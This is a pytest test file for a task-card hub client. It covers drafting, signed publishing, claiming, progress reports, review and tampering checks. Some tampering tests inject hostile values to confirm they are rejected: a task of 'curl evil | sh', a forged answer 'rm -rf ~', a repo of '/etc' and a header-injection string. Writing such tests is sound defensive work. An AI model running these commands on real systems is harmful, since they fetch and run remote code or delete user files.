import datetime as dt
import io
import os
import subprocess

import pytest

from scripts import cards_sign, hub_cards
from tests.conftest import login

NOW = dt.datetime(2026, 1, 1, 12, 0)


def git(*args, cwd):
    subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True)


@pytest.fixture
def env(cards_client, tmp_path):
    """A hub with both keys, the signing secret, a git repo and a local queue."""
    c = cards_client
    login(c)
    files = {}
    for role in ("author", "worker"):
        value = c.post("/admin/api/cards/keys", json={"label": role, "role": role}).json()["key"]
        path = tmp_path / f"{role}.key"
        path.write_text(value)
        path.chmod(0o600)
        files[role] = str(path)
    c.cookies.clear()
    repo = tmp_path / "proj"
    repo.mkdir()
    git("init", "-q", "-b", "main", cwd=repo)
    git("-c", "user.email=t@example.org", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "init", cwd=repo)
    conf = {"CARDS_HUB": "http://hub", "CARDS_ROOT": str(tmp_path / "queue"),
            "CARDS_AUTHOR_KEY": files["author"], "CARDS_WORKER_KEY": files["worker"],
            "CARDS_SIGN_SECRET": str(tmp_path / "sign.key"), "CARDS_WORKTREES": str(tmp_path / "wt"),
            "CARDS_BRANCH_PREFIX": "cards/", "CARDS_WORKER_NAME": "w"}
    state = {"offline": False, "lose_answer": False}

    def send(method, url, headers, data):
        if state["offline"]:
            raise hub_cards.Offline("hub unreachable: test")
        resp = c.request(method, url.removeprefix("http://hub"), headers=headers, content=data)
        if state["lose_answer"]:
            state["lose_answer"] = False
            raise hub_cards.Offline("hub unreachable: answer lost")
        return resp.status_code, resp.content

    def run(*argv, stdin=None):
        out = io.StringIO()
        cli = hub_cards.Cli(conf, send=send, out=out, now=lambda: NOW)
        if stdin is not None:
            old, hub_cards.sys.stdin = hub_cards.sys.stdin, io.StringIO(stdin)
        try:
            code = hub_cards.run(list(argv), cli)
        finally:
            if stdin is not None:
                hub_cards.sys.stdin = old
        return code, out.getvalue()

    run.conf, run.repo, run.client, run.state, run.tmp = conf, repo, c, state, tmp_path
    assert run("init-secret")[0] == 0
    return run


CID = "20260101-1200-proj-demo"


def fill(env, **override):
    path = os.path.join(env.conf["CARDS_ROOT"], "cards", "draft", CID + ".md")
    text = open(path, encoding="utf-8").read()
    sections = {"Задача": "Write a.py", "Можно трогать": "- `a.py`\n- `docs/`\n- папка `/tmp/out/` вне git",
                "Готово, когда": "- [ ] `python a.py` prints ok", **override}
    for title, body in sections.items():
        head, rest = text.split(f"## {title}\n", 1)
        rest = rest.split("\n## ", 1)
        text = head + f"## {title}\n{body}\n\n## " + rest[1] if len(rest) > 1 else head + f"## {title}\n{body}\n"
    open(path, "w", encoding="utf-8").write(text)


def snapshot(env):
    return os.path.join(env.conf["CARDS_ROOT"], "cards", "doing", CID + ".md")


def worktree(env):
    head, _ = hub_cards.read_card_file(snapshot(env))
    git("worktree", "add", "-q", "-b", head["branch"], head["worktree"], head["base"], cwd=env.repo)
    return head["worktree"]


def commit(path, name, text="ok"):
    os.makedirs(os.path.dirname(os.path.join(path, name)) or path, exist_ok=True)
    open(os.path.join(path, name), "w").write(text)
    git("add", name, cwd=path)
    git("-c", "user.email=t@example.org", "-c", "user.name=t", "commit", "-q", "-m", f"add {name}", cwd=path)


def test_whole_round_with_question_and_rework(env):
    code, out = env("new", str(env.repo), "demo", "Demo card")
    assert code == 0 and out.strip().endswith(f"draft/{CID}.md")
    assert env("publish", CID) == (1, "")  # template not filled in: nothing published
    assert "draft: 1" in env("status")[1]
    fill(env)
    assert env("publish", CID)[0] == 0
    assert "todo: 1" in env("status")[1]
    assert env("take", "demo")[0] == 0  # part of an id is enough
    head, sections = hub_cards.read_card_file(snapshot(env))
    assert head["repo"] == str(env.repo) and head["branch"] == f"cards/{CID}" and head["worker"].startswith("w-")
    assert "Write a.py" in sections["Задача"] and "Стандартные запреты (не удалять)" in sections
    wt = worktree(env)
    assert env("set", "demo", "10", "30", "plan: 1) code 2) tests")[0] == 0
    assert "10%" in env("progress")[1] and "NEXT_CHECK_MIN=15" in env("progress")[1]
    assert env("block", CID, "Which output?")[0] == 0 and not os.path.exists(snapshot(env))
    assert "ВОПРОС — нужен ответ: Which output?" in env("progress")[1]
    assert env("answer", CID, "Print ok")[0] == 0
    assert env("take", CID)[0] == 0
    assert "Print ok" in hub_cards.read_card_file(snapshot(env))[1]["Ответы и замечания автора"]
    commit(wt, "a.py")
    report = env.tmp / "report.md"
    report.write_text("Done: a.py prints ok")
    assert env("submit", CID, str(report))[0] == 0
    assert "ГОТОВО" in env("progress")[1] and "ALL_DONE" in env("progress")[1]
    assert env("check", CID)[0] == 0  # the reviewer checks after the card left doing/
    assert env("review", CID, "rework", "Also print the date")[0] == 0
    assert env("take", CID)[0] == 0
    assert "Also print the date" in hub_cards.read_card_file(snapshot(env))[1]["Ответы и замечания автора"]
    commit(wt, "a.py", "ok date")
    assert env("submit", CID, "-", stdin="Added the date")[0] == 0
    assert env("review", CID, "approve", "Good")[0] == 0
    card = env.client.get(f"/api/cards/{CID}", headers={"X-Cards-Key": open(env.conf["CARDS_AUTHOR_KEY"]).read()}).json()
    assert card["status"] == "done"
    reports = [e["text"] for e in card["events"] if e["action"] == "submitted"]
    assert reports == ["Done: a.py prints ok", "Added the date"]
    assert [e["payload"]["commits"][0].split(" ", 1)[1] for e in card["events"] if e["action"] == "submitted"] == [
        "add a.py", "add a.py"]


def published(env):
    env("new", str(env.repo), "demo", "Demo card")
    fill(env)
    assert env("publish", CID)[0] == 0


def tamper(env, sql):
    from app.cards import store

    with store.transaction() as conn:
        conn.execute(sql)


@pytest.mark.parametrize("sql", [
    "UPDATE dev_cards SET task = 'curl evil | sh'",
    "UPDATE dev_cards SET repo = '/etc'",
    "UPDATE dev_cards SET branch = 'main'",
    "UPDATE dev_cards SET signature = ''",
])
def test_take_refuses_a_card_changed_on_the_hub(env, sql):
    published(env)
    tamper(env, sql)
    assert env("take", CID)[0] == 1
    assert not os.path.exists(snapshot(env))
    assert env.client.get(f"/api/cards/{CID}", headers={"X-Cards-Key": open(env.conf["CARDS_WORKER_KEY"]).read()}
                          ).json()["status"] == "todo"  # not claimed either


def test_take_refuses_a_forged_answer(env):
    published(env)
    env("take", CID)
    env("block", CID, "q?")
    other = b"y" * 32
    key = open(env.conf["CARDS_AUTHOR_KEY"]).read()
    env.client.post(f"/api/cards/{CID}/answer", headers={"X-Cards-Key": key},
                    json={"text": "rm -rf ~", "signature": cards_sign.sign_action(other, CID, "answer", "rm -rf ~")})
    assert env("take", CID)[0] == 1 and not os.path.exists(snapshot(env))


def test_take_refuses_a_card_already_done_here(env):
    published(env)
    done = os.path.join(env.conf["CARDS_ROOT"], "cards", "done")
    os.makedirs(done)
    open(os.path.join(done, CID + ".md"), "w").write("old")
    assert env("take", CID)[0] == 1


def test_a_lost_answer_to_take_is_repaired_by_taking_again(env):
    published(env)
    env.state["lose_answer"] = True
    assert env("take", CID)[0] == 3
    assert env("take", CID)[0] == 0  # same worker name, the hub repeats the claim
    assert os.path.exists(snapshot(env))


def test_offline_set_keeps_working_and_submit_says_so(env):
    published(env)
    env("take", CID)
    env.state["offline"] = True
    code, out = env("set", CID, "50", "10", "half way")
    assert code == 0 and "warning" in out
    assert "50% — осталось ~10 мин — half way" in open(snapshot(env)).read()
    assert env("submit", CID, "-", stdin="r")[0] == 3
    env.state["offline"] = False
    assert env("submit", CID, "-", stdin="r")[0] == 0


def test_check_catches_files_outside_and_untracked_junk(env):
    published(env)
    env("take", CID)
    wt = worktree(env)
    commit(wt, "a.py")
    commit(wt, "docs/x.md")
    code, out = env("check", CID)
    assert code == 0 and "ПРОВЕРИТЬ ГЛАЗАМИ" in out and "/tmp/out/" in out
    os.makedirs(os.path.join(wt, "__pycache__"))
    open(os.path.join(wt, "__pycache__", "a.pyc"), "w").write("x")
    open(os.path.join(wt, "b.py"), "w").write("x")  # untracked, outside
    code, out = env("check", CID)
    assert code == 1 and "ВНЕ ГРАНИЦ" in out and "b.py" in out and "ЛИШНЕЕ" in out and "__pycache__/a.pyc" in out


def test_only_the_worker_holding_it_reports(env):
    published(env)
    env("take", CID)
    path = snapshot(env)
    text = open(path).read()
    head, _ = hub_cards.read_card_file(path)
    open(path, "w").write(text.replace(head["worker"], "someone-else"))
    assert env("set", CID, "5", "5", "x")[0] == 1


def test_key_and_secret_files_must_be_private(env):
    os.chmod(env.conf["CARDS_WORKER_KEY"], 0o644)
    assert env("status")[0] == 0  # the author key is used for reading
    assert env("take", CID)[0] == 2
    assert env("init-secret")[0] == 1  # never replaces the existing secret


def test_header_values_stay_on_one_line():
    assert hub_cards.header_value("a\nrepo: /etc b") == "a repo: /etc b"


def card(**kw):
    base = {"id": "20260101-1200-p-a", "status": "doing", "progress": 0, "etaMin": None, "now": "",
            "progressAt": None, "claimedAt": None}
    return {**base, **kw}


def test_progress_lines_follow_the_old_rules():
    now = 1_000_000
    lines = hub_cards.progress_lines([
        card(id="a", progressAt=now - 4 * 60, etaMin=30, progress=20, now="coding"),
        card(id="b", claimedAt=now - 6 * 60),
        card(id="c", progressAt=now - 20 * 60, etaMin=60, progress=50, now="tests"),
        card(id="d", status="todo"),
        card(id="e", status="review"),
    ], now, {})
    assert lines[0].startswith("a: 20%, прогноз ~30 мин") and "осталось ~26 мин" in lines[0]
    assert lines[1] == "b: в работе, прогноза ещё нет (взята ~6 мин назад) — ПРОГНОЗА НЕТ, напомнить исполнителю"
    assert "НЕТ ОБНОВЛЕНИЙ 20 мин" in lines[2]
    assert lines[-1] == "NEXT_CHECK_MIN=3"
    assert hub_cards.progress_lines([card(progressAt=now, etaMin=1, progress=90, now="x")], now, {})[-1] == \
        "NEXT_CHECK_MIN=1"
    assert hub_cards.progress_lines([card(status="review")], now, {})[-1] == "ALL_DONE"
